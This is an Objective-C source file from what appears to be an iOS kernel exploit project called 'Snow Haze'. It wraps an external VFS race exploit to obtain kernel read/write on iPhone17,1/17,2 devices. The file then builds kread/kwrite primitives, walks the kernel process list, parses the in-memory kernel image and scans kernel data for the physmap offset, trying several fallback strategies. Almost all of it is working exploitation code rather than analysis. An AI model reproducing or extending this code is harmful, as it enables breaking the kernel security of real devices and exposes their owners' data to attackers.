/*
 * standalone_shim.m — kread/kwrite/phystokv without libjailbreak
 *
 * Uses the early KRW from silentIO.m (gPrimitives.kreadbuf/kwritebuf)
 * and hardcoded offsets from kernel_offsets_26_0.h.
 */

#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/utsname.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

#include "standalone_shim.h"
#include "../plugin/kernel_offsets_26_0.h"

/* Globals from silentIO.m */
typedef void (^kernel_map_accessor)(void *ptr);
struct kernel_primitives {
    int (*kreadbuf)(uint64_t kaddr, void *output, size_t size);
    int (*kwritebuf)(uint64_t kaddr, const void *input, size_t size);
    int (*physreadbuf)(uint64_t physaddr, void *output, size_t size);
    int (*physwritebuf)(uint64_t physaddr, const void *input, size_t size);
    unsigned krwMinSafeReadSize;
    uint64_t (*kcall)(uint64_t func, int argc, const uint64_t *argv);
    void (*kexec)(void *state);
    int (*kalloc_global)(uint64_t *addr, uint64_t size);
    int (*kalloc_local)(uint64_t *addr, uint64_t size);
    int (*kfree_global)(uint64_t addr, uint64_t size);
    int (*kmap)(uint64_t pa, uint64_t size, void **uaddr);
    int (*physaccess_mapped)(uint64_t pa, uint64_t size, kernel_map_accessor accessorBlock);
    uint64_t (*vtophys)(uint64_t ttep, uint64_t va);
    uint64_t (*phystokv)(uint64_t pa);
};

struct system_info {
    struct { uint64_t slide; uint64_t staticBase; } kernelConstant;
};

struct kernel_primitives gPrimitives = {0};
struct system_info gSystemInfo = {0};

uint64_t g_physmap_offset = 0;
uint64_t g_kernel_slide_ext = 0;
uint64_t g_kernel_ttep = 0;

/* ---- Rate limiter for kread64 ---- */

static uint32_t g_kread_count = 0;
static uint32_t g_kread_limit = 10000;
static uint8_t  g_kread_warned = 0;

uint32_t snow_reads_remaining(void) {
    return g_kread_count >= g_kread_limit ? 0 : g_kread_limit - g_kread_count;
}

void snow_set_read_limit(uint32_t n) {
    g_kread_limit = n;
    g_kread_warned = 0;
}

void snow_reset_read_count(void) {
    g_kread_count = 0;
    g_kread_warned = 0;
}

/* silentIO.m entry point */
extern int exploit_init(const char *flavor);

/* ---- Persistent Logging ---- */

#define SNOW_UDP_PORT 9876

static snow_log_fn g_log_cb = NULL;
static int g_log_fd = -1;
static int g_udp_sock = -1;
static struct sockaddr_in g_udp_dest;

static void snow_log_init_persist(void) {
    if (g_log_fd >= 0) return;

    NSArray *paths = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    if (paths.count > 0) {
        NSString *logPath = [paths[0] stringByAppendingPathComponent:@"snow_log.txt"];
        g_log_fd = open(logPath.UTF8String, O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (g_log_fd >= 0) {
            NSLog(@"[snow] log file: %@", logPath);
            char marker[128];
            NSString *ts = [NSDateFormatter localizedStringFromDate:[NSDate date]
                            dateStyle:NSDateFormatterShortStyle
                            timeStyle:NSDateFormatterMediumStyle];
            snprintf(marker, sizeof(marker),
                     "\n====== SESSION %s ======\n", ts.UTF8String);
            write(g_log_fd, marker, strlen(marker));
            fsync(g_log_fd);
        }
    }

    g_udp_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (g_udp_sock >= 0) {
        int yes = 1;
        setsockopt(g_udp_sock, SOL_SOCKET, SO_BROADCAST, &yes, sizeof(yes));
        memset(&g_udp_dest, 0, sizeof(g_udp_dest));
        g_udp_dest.sin_family = AF_INET;
        g_udp_dest.sin_port = htons(SNOW_UDP_PORT);
        g_udp_dest.sin_addr.s_addr = INADDR_BROADCAST;
    }
}

void snow_set_log_callback(snow_log_fn fn) { g_log_cb = fn; }

void snow_log(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);

    if (g_log_cb) g_log_cb(buf);
    NSLog(@"%s", buf);

    snow_log_init_persist();

    size_t len = strlen(buf);
    if (g_log_fd >= 0) {
        write(g_log_fd, buf, len);
        write(g_log_fd, "\n", 1);
        fsync(g_log_fd);
    }
    if (g_udp_sock >= 0) {
        sendto(g_udp_sock, buf, len, 0,
               (struct sockaddr *)&g_udp_dest, sizeof(g_udp_dest));
    }
}

/* ---- Primitives ---- */

static void rate_check(void) {
    static const uint32_t thresholds[] = {25, 50, 75, 90};
    for (int i = 0; i < 4; i++) {
        uint8_t bit = (uint8_t)(1u << i);
        if (g_kread_warned & bit) continue;
        if ((uint64_t)g_kread_count * 100 >= (uint64_t)g_kread_limit * thresholds[i]) {
            g_kread_warned |= bit;
            snow_log("[rate] %u%% of read limit (%u/%u)",
                     thresholds[i], g_kread_count, g_kread_limit);
        }
    }
}

uint64_t shim_kread64(uint64_t kva) {
    if (!gPrimitives.kreadbuf) return 0;
    if (kva < 0xffffffc000000000ULL && kva != 0) return 0;
    if (g_kread_count >= g_kread_limit) return 0;
    g_kread_count++;
    rate_check();
    uint64_t val = 0;
    gPrimitives.kreadbuf(kva, &val, 8);
    return val;
}

int shim_kreadbuf(uint64_t kva, void *buf, size_t size) {
    if (!gPrimitives.kreadbuf) return -1;
    if (kva < 0xffffffc000000000ULL && kva != 0) return -1;
    if (g_kread_count >= g_kread_limit) return -1;
    g_kread_count++;
    rate_check();
    return gPrimitives.kreadbuf(kva, buf, size);
}

void shim_kwrite64(uint64_t kva, uint64_t val) {
    if (!gPrimitives.kwritebuf) return;
    uint8_t tmp[32];
    if (shim_kreadbuf(kva, tmp, 32) != 0) return;
    *(uint64_t *)tmp = val;
    gPrimitives.kwritebuf(kva, tmp, 32);
}

uint64_t shim_kread_ptr(uint64_t kva) {
    uint64_t val = shim_kread64(kva);
    if (!val) return 0;
    val |= 0xffffff8000000000ULL;
    return val;
}

uint64_t shim_phystokv(uint64_t pa) {
    if (!g_physmap_offset) return 0;
    return pa + g_physmap_offset;
}

uint64_t shim_proc_find(pid_t pid) {
    uint64_t allproc = shim_kread_ptr(KSYM_ALLPROC + g_kernel_slide_ext);
    if (!allproc) return 0;
    uint64_t proc = allproc;
    for (int i = 0; i < 2048 && proc; i++) {
        int32_t p_pid = (int32_t)(shim_kread64(proc + KOFF_PROC_PID) & 0xFFFFFFFF);
        if (p_pid == pid) return proc;
        uint64_t next = shim_kread_ptr(proc + 0x8);
        if (!next) break;
        proc = next;
    }
    return 0;
}

/* ---- Scan helper: look for gVirtBase/gPhysBase pair in a VA range ---- */

#define IS_KVA(x)       ((x) >= 0xfffffff000000000ULL)
#define IS_DRAM_WIDE(x) ((x) >= 0x100000000ULL && (x) < 0x20000000000ULL)

static int score_pair(uint64_t v, uint64_t p, uint64_t dram_base, uint64_t ttep_pa) {
    int s = 0;
    if (p && (p & ((1ULL << 40) - 1)) == 0) s += 25;
    else if (p && (p & ((1ULL << 35) - 1)) == 0) s += 20;
    else if (p && (p & ((1ULL << 30) - 1)) == 0) s += 15;
    if (p == dram_base) s += 25;
    if (v >= 0xffffffe000000000ULL && v < 0xffffffff00000000ULL) s += 20;
    else if (v >= 0xffffffc000000000ULL) s += 10;
    uint64_t off = v - p;
    if ((off & 0xFFF) == 0 && off >= 0xffffffc000000000ULL) s += 15;
    uint64_t tr = ttep_pa + off;
    if (tr >= 0xffffffc000000000ULL) s += 15;
    return s;
}

static int scan_for_physmap_globals(uint64_t lo, uint64_t hi,
                                    uint64_t dram_base, uint64_t ttep_pa,
                                    uint64_t *out_virt, uint64_t *out_phys)
{
    uint64_t total = (hi - lo) / 8;
    uint64_t progress = 0;
    int candidates = 0;
    int best_score = 0;
    int best_confirmed = 0;

    #define SCAN_BLK 4
    uint64_t blk[SCAN_BLK];

    for (uint64_t a = lo; a < hi; a += SCAN_BLK * 8) {
        size_t chunk = (hi - a >= SCAN_BLK * 8) ? SCAN_BLK * 8 : (size_t)(hi - a);
        int nvals = (int)(chunk / 8);

        if (shim_kreadbuf(a, blk, chunk) != 0) {
            progress += nvals;
            continue;
        }

        for (int bi = 0; bi < nvals; bi++) {
            progress++;
            if ((progress % 8192) == 0)
                snow_log("[shim]   scan %llu/%llu (%d%%)",
                         (unsigned long long)progress, (unsigned long long)total,
                         total ? (int)(progress * 100 / total) : 0);

            uint64_t v = blk[bi];
            if (v < 0xffffff8000000000ULL) continue;
            if ((v & 0xFFF) != 0) continue;

            uint64_t addr = a + (uint64_t)bi * 8;

            for (int d = -16; d <= 16; d++) {
                if (d == 0) continue;
                uint64_t na = addr + d * 8;
                if (na < lo || na >= hi) continue;
                uint64_t nv = shim_kread64(na);
                if (nv < dram_base || nv >= dram_base + 0x800000000ULL) continue;
                if ((nv & 0xFFF) != 0) continue;

                uint64_t off = v - nv;
                uint64_t test_kva = ttep_pa + off;
                if (test_kva < 0xffffff8000000000ULL) continue;

                candidates++;
                int sc = score_pair(v, nv, dram_base, ttep_pa);

                int pte_valid = 0;
                if (sc >= 60) {
                    uint64_t pte = shim_kread64(test_kva);
                    uint64_t pte_pa = pte & 0x0000FFFFFFFFF000ULL;
                    pte_valid = (pte & 3) && pte_pa >= dram_base &&
                                pte_pa < dram_base + 0x800000000ULL;
                    if (pte_valid) sc += 20;
                    snow_log("[shim]   #%d @ %llx: V=%llx P=%llx score=%d PTE=%s",
                             candidates, (unsigned long long)addr,
                             (unsigned long long)v, (unsigned long long)nv,
                             sc, pte_valid ? "OK" : "fail");
                } else if (candidates <= 5) {
                    snow_log("[shim]   #%d @ %llx: V=%llx P=%llx score=%d (low)",
                             candidates, (unsigned long long)addr,
                             (unsigned long long)v, (unsigned long long)nv, sc);
                }

                if (sc > best_score) {
                    best_score = sc;
                    *out_virt = v;
                    *out_phys = nv;
                    best_confirmed = pte_valid;
                }

                if (pte_valid && sc >= 100) return -1;
            }
        }
    }
    #undef SCAN_BLK
    if (best_confirmed) return -1;
    return candidates;
}

/* ---- Discover physmap offset ---- */

static int discover_physmap(void) {
    /* ==== Phase 0: Read kernel_pmap pointer ==== */
    uint64_t kpmap_ptr = shim_kread_ptr(KSYM_KERNEL_PMAP + g_kernel_slide_ext);
    if (!kpmap_ptr) {
        snow_log("[shim] FAIL: kernel_pmap read returned 0");
        return -1;
    }
    snow_log("[shim] kernel_pmap = %llx", (unsigned long long)kpmap_ptr);

    /* ==== Phase 0b: Read cpu_ttep from adjacent global ====
     * KSYM_KERNEL_PMAP_TTEP = KSYM_KERNEL_PMAP + 0x8.
     * This reads the SYMBOL AREA (the global variable next to kernel_pmap),
     * NOT the pmap struct at offset 0x8. On SPTM/T8140, this adjacent global
     * holds the PA of the root page table (equivalent to cpu_ttep). */
    uint64_t cpu_ttep_raw = shim_kread64(KSYM_KERNEL_PMAP_TTEP + g_kernel_slide_ext);
    snow_log("[shim] *(kernel_pmap_sym+8) = %llx", (unsigned long long)cpu_ttep_raw);

    if (IS_DRAM_WIDE(cpu_ttep_raw) && (cpu_ttep_raw & 0x3FFF) == 0) {
        g_kernel_ttep = cpu_ttep_raw;
        snow_log("[shim] cpu_ttep = %llx (adjacent global, 16K-aligned)",
                 (unsigned long long)cpu_ttep_raw);
    } else {
        snow_log("[shim] WARN: adjacent value not a valid cpu_ttep");
    }

    /* ==== Phase 1: Dump globals near kernel_pmap symbol ====
     * Scan ±256 bytes to find gVirtBase/gPhysBase/other globals. */
    snow_log("[shim] globals near kernel_pmap symbol (±256):");
    uint64_t sym = KSYM_KERNEL_PMAP + g_kernel_slide_ext;
    for (int d = -32; d <= 32; d++) {
        uint64_t v = shim_kread64(sym + d * 8);
        if (v != 0)
            snow_log("[shim]   sym%+4d = %016llx", d * 8, (unsigned long long)v);
    }

    /* ==== Phase 2: Extended pmap struct dump (64 slots = 512 bytes) ==== */
    #define PMAP_SCAN_SLOTS 64
    uint64_t vals[PMAP_SCAN_SLOTS];
    memset(vals, 0, sizeof(vals));
    snow_log("[shim] pmap struct dump (%d slots):", PMAP_SCAN_SLOTS);
    if (shim_kreadbuf(kpmap_ptr, vals, PMAP_SCAN_SLOTS * 8) != 0) {
        snow_log("[shim] WARN: bulk pmap read failed, falling back to individual");
        for (int i = 0; i < PMAP_SCAN_SLOTS; i++)
            vals[i] = shim_kread64(kpmap_ptr + (uint64_t)i * 8);
    }
    for (int i = 0; i < PMAP_SCAN_SLOTS; i++) {
        if (vals[i] != 0)
            snow_log("[shim]   +0x%03x = %016llx", i * 8, (unsigned long long)vals[i]);
    }

    /* ==== Strategy 1: tte/ttep KVA-PA pair (pre-SPTM kernels) ==== */
    for (int i = 0; i < PMAP_SCAN_SLOTS; i++) {
        if (!IS_KVA(vals[i])) continue;
        uint64_t tte = vals[i];
        int jmin = (i > 4) ? i - 4 : 0;
        int jmax = (i + 5 < PMAP_SCAN_SLOTS) ? i + 5 : PMAP_SCAN_SLOTS;
        for (int j = jmin; j < jmax; j++) {
            if (j == i) continue;
            if (!IS_DRAM_WIDE(vals[j])) continue;
            uint64_t ttep = vals[j];
            if (tte <= ttep) continue;
            uint64_t offset = tte - ttep;
            if (offset < 0xffffffc000000000ULL) continue;
            snow_log("[shim] S1 HIT: tte=%llx ttep=%llx offset=%llx",
                     (unsigned long long)tte, (unsigned long long)ttep,
                     (unsigned long long)offset);
            g_physmap_offset = offset;
            g_kernel_ttep = ttep;
            return 0;
        }
    }
    snow_log("[shim] S1: no tte/ttep pair in pmap struct");

    /* ==== Determine DRAM base for scanning ==== */
    uint64_t ttep_pa = g_kernel_ttep;
    if (!ttep_pa) {
        uint64_t pte0 = vals[0];
        if ((pte0 & 3) == 3) {
            ttep_pa = pte0 & 0x0000FFFFFFFFF000ULL;
            g_kernel_ttep = ttep_pa;
            snow_log("[shim] ttep_pa = %llx (from pmap PTE descriptor)", (unsigned long long)ttep_pa);
        }
    }
    if (!ttep_pa) {
        snow_log("[shim] FAIL: no cpu_ttep and no PTE in pmap[+0]");
        return -1;
    }

    uint64_t dram_base;
    if (ttep_pa >= 0x10000000000ULL && ttep_pa < 0x10800000000ULL)
        dram_base = 0x10000000000ULL;
    else if (ttep_pa >= 0x800000000ULL && ttep_pa < 0x1000000000ULL)
        dram_base = 0x800000000ULL;
    else
        dram_base = ttep_pa & ~0x3FFFFFFFULL;

    snow_log("[shim] dram_base = %llx, ttep_pa = %llx",
             (unsigned long long)dram_base, (unsigned long long)ttep_pa);

    /* ==== Strategy 2: Parse kernel MachO header for __DATA_CONST ====
     * gVirtBase/gPhysBase are SECURITY_READ_ONLY_LATE variables,
     * stored in __DATA_CONST — NOT in __DATA/__BSS/__COMMON.
     * Buffered: read header+commands in 4KB chunks (~2 reads for typical kernel). */

    uint64_t dc_va = 0, dc_size = 0;
    uint64_t mh_addr = KC_KERNEL_VA + g_kernel_slide_ext;

    #define MH_BUF_SZ 4096
    uint8_t mh_buf[MH_BUF_SZ];
    uint32_t mh_buf_off = 0, mh_buf_len = 0;

    if (shim_kreadbuf(mh_addr, mh_buf, 32) != 0) {
        snow_log("[shim] kernel MachO: cannot read header at %llx",
                 (unsigned long long)mh_addr);
        goto s2_done;
    }

    uint32_t mh_magic;
    memcpy(&mh_magic, mh_buf, 4);
    if (mh_magic != 0xFEEDFACF) {
        snow_log("[shim] kernel MachO: unexpected magic %08x at %llx",
                 mh_magic, (unsigned long long)mh_addr);
        goto s2_done;
    }

    uint32_t ncmds, sizeofcmds;
    memcpy(&ncmds, mh_buf + 16, 4);
    memcpy(&sizeofcmds, mh_buf + 20, 4);
    snow_log("[shim] kernel MachO: ncmds=%u sizeofcmds=%u", ncmds, sizeofcmds);

    {
        uint64_t cmds_base = mh_addr + 32;
        uint32_t pos = 0;

        if (sizeofcmds <= MH_BUF_SZ) {
            if (shim_kreadbuf(cmds_base, mh_buf, sizeofcmds) == 0) {
                mh_buf_off = 0;
                mh_buf_len = sizeofcmds;
            }
        } else {
            uint32_t chunk = MH_BUF_SZ < sizeofcmds ? MH_BUF_SZ : sizeofcmds;
            if (shim_kreadbuf(cmds_base, mh_buf, chunk) == 0) {
                mh_buf_off = 0;
                mh_buf_len = chunk;
            }
        }

        for (uint32_t c = 0; c < ncmds && c < 80 && pos < sizeofcmds; c++) {
            if (pos < mh_buf_off || pos + 8 > mh_buf_off + mh_buf_len) {
                uint32_t remain = sizeofcmds - pos;
                uint32_t chunk = remain < MH_BUF_SZ ? remain : MH_BUF_SZ;
                if (shim_kreadbuf(cmds_base + pos, mh_buf, chunk) != 0) break;
                mh_buf_off = pos;
                mh_buf_len = chunk;
            }

            uint8_t *p = mh_buf + (pos - mh_buf_off);
            uint32_t cmd_type, cmd_size;
            memcpy(&cmd_type, p, 4);
            memcpy(&cmd_size, p + 4, 4);
            if (cmd_size < 8 || cmd_size > sizeofcmds - pos) break;

            if (cmd_type == 0x19 && cmd_size >= 72) {
                if (pos + 40 > mh_buf_off + mh_buf_len) {
                    uint32_t remain = sizeofcmds - pos;
                    uint32_t chunk = remain < MH_BUF_SZ ? remain : MH_BUF_SZ;
                    if (shim_kreadbuf(cmds_base + pos, mh_buf, chunk) != 0) break;
                    mh_buf_off = pos;
                    mh_buf_len = chunk;
                    p = mh_buf;
                }

                char seg_name[17] = {0};
                memcpy(seg_name, p + 8, 16);

                uint64_t seg_va, seg_sz;
                memcpy(&seg_va, p + 24, 8);
                memcpy(&seg_sz, p + 32, 8);

                if (memcmp(seg_name, "__DATA_CONST", 12) == 0 && seg_name[12] == '\0') {
                    dc_va = seg_va;
                    dc_size = seg_sz;
                    snow_log("[shim] __DATA_CONST: va=%llx size=%llx (%llu KB)",
                             (unsigned long long)dc_va,
                             (unsigned long long)dc_size,
                             (unsigned long long)(dc_size / 1024));
                } else if (!dc_va) {
                    snow_log("[shim]   seg[%u]: %.16s va=%llx sz=%llx",
                             c, seg_name, (unsigned long long)seg_va, (unsigned long long)seg_sz);
                }
            }
            pos += cmd_size;
        }
    }
    s2_done: ;

    /* ==== Strategy 2a: Scan __DATA_CONST for gVirtBase/gPhysBase ==== */
    uint64_t best_virt = 0, best_phys = 0;
    int scan_rc = 0;

    if (dc_va && dc_size) {
        uint64_t scan_lo = dc_va + g_kernel_slide_ext;
        uint64_t scan_hi = scan_lo + dc_size;
        scan_lo = (scan_lo + 7) & ~7ULL;
        scan_hi = scan_hi & ~7ULL;

        if (dc_size > 0x80000) {
            snow_log("[shim] __DATA_CONST %llu KB — capping scan to last 512 KB",
                     (unsigned long long)(dc_size / 1024));
            scan_lo = scan_hi - 0x80000;
        }

        snow_log("[shim] S2a: scanning __DATA_CONST %llx..%llx",
                 (unsigned long long)scan_lo, (unsigned long long)scan_hi);

        scan_rc = scan_for_physmap_globals(scan_lo, scan_hi, dram_base, ttep_pa,
                                           &best_virt, &best_phys);
        snow_log("[shim] S2a: %d candidates%s", scan_rc < 0 ? 1 : scan_rc,
                 scan_rc == -1 ? " (CONFIRMED)" : "");
    }

    /* Save unconfirmed best as fallback before trying other strategies */
    uint64_t fallback_virt = 0, fallback_phys = 0;
    if (scan_rc > 0 && best_virt && scan_rc != -1) {
        fallback_virt = best_virt;
        fallback_phys = best_phys;
        best_virt = 0;
        best_phys = 0;
        snow_log("[shim] S2a: saved unconfirmed fallback V=%llx P=%llx",
                 (unsigned long long)fallback_virt, (unsigned long long)fallback_phys);
    }

    /* ==== Strategy 2b: Scan DATA/BSS/COMMON (fallback) ==== */
    if (scan_rc != -1 && !best_virt) {
        uint64_t safe_lo = KC_DATA_VA + g_kernel_slide_ext;
        uint64_t safe_hi = (KC_BSS_VA + KC_BSS_SIZE + 7) & ~7ULL;
        safe_hi += g_kernel_slide_ext;

        snow_log("[shim] S2b: scanning DATA/BSS %llx..%llx (%llu KB)",
                 (unsigned long long)safe_lo, (unsigned long long)safe_hi,
                 (unsigned long long)((safe_hi - safe_lo) / 1024));

        scan_rc = scan_for_physmap_globals(safe_lo, safe_hi, dram_base, ttep_pa,
                                           &best_virt, &best_phys);
        if (scan_rc == -1)
            snow_log("[shim] S2b: CONFIRMED match");
    }

    /* ==== Strategy 2c: Uncapped __DATA_CONST first half ==== */
    if (scan_rc != -1 && !best_virt && dc_va && dc_size > 0x80000) {
        uint64_t scan_lo = dc_va + g_kernel_slide_ext;
        uint64_t scan_hi = scan_lo + 0x80000;
        scan_lo = (scan_lo + 7) & ~7ULL;
        scan_hi = scan_hi & ~7ULL;

        snow_log("[shim] S2c: scanning __DATA_CONST first 512 KB %llx..%llx",
                 (unsigned long long)scan_lo, (unsigned long long)scan_hi);

        scan_rc = scan_for_physmap_globals(scan_lo, scan_hi, dram_base, ttep_pa,
                                           &best_virt, &best_phys);
    }

    /* ==== Strategy 3: Adaptive search for physmap_offset ====
     * Coarse pass with 16GB step, then binary search with 1GB step.
     * ~26 reads instead of ~350 linear. */
    if (scan_rc != -1 && !best_virt && ttep_pa) {
        snow_log("[shim] S3: adaptive physmap_offset search");

        uint64_t off_lo = 0xfffffea000000000ULL;
        uint64_t off_hi = 0xffffff8000000000ULL;
        uint64_t step_fine = 0x40000000ULL;
        uint64_t step_coarse = step_fine * 16;
        int tries = 0;
        uint64_t coarse_hit = 0;
        int found_coarse = 0;

        for (uint64_t trial = off_lo; trial <= off_hi; trial += step_coarse) {
            uint64_t kva = ttep_pa + trial;
            if (kva < 0xffffffc000000000ULL) continue;
            uint64_t got = shim_kread64(kva);
            tries++;
            if (!got || !(got & 3)) continue;
            uint64_t pte_pa = got & 0x0000FFFFFFFFF000ULL;
            if (pte_pa < dram_base || pte_pa >= dram_base + 0x800000000ULL) continue;

            uint64_t got2 = shim_kread64(kva + 8);
            tries++;
            if ((got2 & 3) && ((got2 & 0x0000FFFFFFFFF000ULL) >= dram_base)) {
                snow_log("[shim] S3 coarse HIT: offset=%llx PTE=%llx,%llx (%d reads)",
                         (unsigned long long)trial,
                         (unsigned long long)got, (unsigned long long)got2, tries);
                g_physmap_offset = trial;
                best_virt = trial + dram_base;
                best_phys = dram_base;
                goto physmap_found;
            }
            coarse_hit = trial;
            found_coarse = 1;
            snow_log("[shim] S3 coarse single: offset=%llx PTE=%llx",
                     (unsigned long long)trial, (unsigned long long)got);
        }

        if (found_coarse) {
            uint64_t search_lo = (coarse_hit > step_coarse) ? coarse_hit - step_coarse : off_lo;
            uint64_t search_hi = (coarse_hit + step_coarse <= off_hi) ? coarse_hit + step_coarse : off_hi;
            snow_log("[shim] S3 refine: %llx..%llx step=%llx",
                     (unsigned long long)search_lo, (unsigned long long)search_hi,
                     (unsigned long long)step_fine);

            uint64_t a = search_lo, b = search_hi;
            while (b - a > step_fine) {
                uint64_t mid = a + ((b - a) / step_fine / 2) * step_fine;
                uint64_t kva = ttep_pa + mid;
                if (kva < 0xffffffc000000000ULL) { a = mid + step_fine; tries++; continue; }
                uint64_t got = shim_kread64(kva);
                tries++;
                if (got && (got & 3)) {
                    uint64_t pp = got & 0x0000FFFFFFFFF000ULL;
                    if (pp >= dram_base && pp < dram_base + 0x800000000ULL) {
                        uint64_t got2 = shim_kread64(kva + 8);
                        tries++;
                        if ((got2 & 3) && ((got2 & 0x0000FFFFFFFFF000ULL) >= dram_base)) {
                            snow_log("[shim] S3 refined: offset=%llx (%d reads)",
                                     (unsigned long long)mid, tries);
                            g_physmap_offset = mid;
                            best_virt = mid + dram_base;
                            best_phys = dram_base;
                            goto physmap_found;
                        }
                        b = mid;
                        continue;
                    }
                }
                a = mid + step_fine;
            }
        }
        snow_log("[shim] S3: not found in %d reads", tries);
    }

    if (!best_virt && fallback_virt) {
        snow_log("[shim] No confirmed result — using unconfirmed fallback V=%llx P=%llx",
                 (unsigned long long)fallback_virt, (unsigned long long)fallback_phys);
        best_virt = fallback_virt;
        best_phys = fallback_phys;
    }

    if (!best_virt) {
        snow_log("[shim] FAIL: no strategy found gVirtBase/gPhysBase");
        snow_log("[shim] reads used: %u / %u", g_kread_count, g_kread_limit);
        snow_log("[shim] cpu_ttep = %llx (available for direct use)",
                 (unsigned long long)g_kernel_ttep);
        return -1;
    }

physmap_found:

    g_physmap_offset = best_virt - best_phys;
    snow_log("[shim] === RESULT ===");
    snow_log("[shim] gVirtBase=%llx gPhysBase=%llx",
             (unsigned long long)best_virt, (unsigned long long)best_phys);
    snow_log("[shim] physmap_offset = %llx", (unsigned long long)g_physmap_offset);

    /* ==== Verification: lightweight page table walk ====
     * Read L0→L1 entries for ttep's KVA to confirm the offset produces
     * a valid translation. Only 2-3 extra reads. */
    {
        uint64_t verify_kva = ttep_pa + g_physmap_offset;
        int v_ok = 0;
        if (verify_kva >= 0xffffffc000000000ULL && ttep_pa) {
            uint64_t l0_idx = (verify_kva >> 39) & 0x1FF;
            uint64_t l0e = shim_kread64(ttep_pa + g_physmap_offset + l0_idx * 8);
            if (l0e && (l0e & 3) == 3) {
                uint64_t l1_base = l0e & 0x0000FFFFFFFFF000ULL;
                uint64_t l1_idx = (verify_kva >> 30) & 0x1FF;
                uint64_t l1_kva = l1_base + g_physmap_offset + l1_idx * 8;
                if (l1_kva >= 0xffffffc000000000ULL) {
                    uint64_t l1e = shim_kread64(l1_kva);
                    if (l1e && (l1e & 3)) {
                        v_ok = 1;
                        snow_log("[shim] VERIFY OK: L0[%llu]=%llx L1[%llu]=%llx",
                                 (unsigned long long)l0_idx, (unsigned long long)l0e,
                                 (unsigned long long)l1_idx, (unsigned long long)l1e);
                    }
                }
            }
            if (!v_ok)
                snow_log("[shim] VERIFY WARN: page table walk for phystokv(ttep) failed");
        }
    }

    snow_log("[shim] reads used: %u / %u", g_kread_count, g_kread_limit);
    return 0;

    #undef IS_KVA
    #undef IS_DRAM_WIDE
    #undef PMAP_SCAN_SLOTS
}

/* ---- Device check ---- */

bool snow_check_device(char *out_info, int out_len) {
    struct utsname u = {0};
    uname(&u);
    snprintf(out_info, out_len, "%s / %s", u.machine, u.release);
    bool ok = (strstr(u.machine, "iPhone17,1") != NULL ||
               strstr(u.machine, "iPhone17,2") != NULL);
    snow_log("[check] machine=%s release=%s %s",
             u.machine, u.release, ok ? "OK" : "UNSUPPORTED");
    return ok;
}

/* ---- Run summary ---- */

static void write_run_summary(const char *result, uint64_t found_value) {
    if (g_log_fd < 0) return;
    char line[256];
    int len = snprintf(line, sizeof(line),
        "[summary] reads=%u budget=%u result=%s value=0x%llx\n",
        g_kread_count, g_kread_limit, result ? result : "unknown",
        (unsigned long long)found_value);
    if (len > 0) {
        write(g_log_fd, line, (size_t)len);
        fsync(g_log_fd);
    }
}

/* ---- Exploit wrapper ---- */

static int g_exploit_done = 0;

int snow_run_exploit(void) {
    snow_log("========================================");
    snow_log("Snow Haze — Kernel Exploit (v23)");
    snow_log("========================================");

    if (g_exploit_done) {
        snow_log("[exploit] already ran — reboot required to retry");
        return -99;
    }

    snow_log("[exploit] starting pe_v2 VFS race...");
    snow_log("[exploit] if device panics here, reboot and try again");
    snow_log("[exploit] (SPTM may block physmap access during race)");

    int r = exploit_init("default");
    g_exploit_done = 1;
    if (r != 0) {
        snow_log("[exploit] FAILED: %d", r);
        return r;
    }

    g_kernel_slide_ext = gSystemInfo.kernelConstant.slide;
    snow_log("[exploit] kernel_slide = %llx", (unsigned long long)g_kernel_slide_ext);

    r = discover_physmap();
    if (r != 0) {
        snow_log("[exploit] physmap discovery failed: %d", r);
        snow_log("[exploit] cpu_ttep = %llx", (unsigned long long)g_kernel_ttep);
        write_run_summary("fail", 0);
        return r;
    }

    snow_log("[exploit] kernel r/w + physmap ready");
    write_run_summary("ok", g_physmap_offset);
    return 0;
}

/* ---- SPTM probe wrapper ---- */

int snow_run_sptm_probe(void) {
    extern int standalone_sptm_probe(void);
    return standalone_sptm_probe();
}
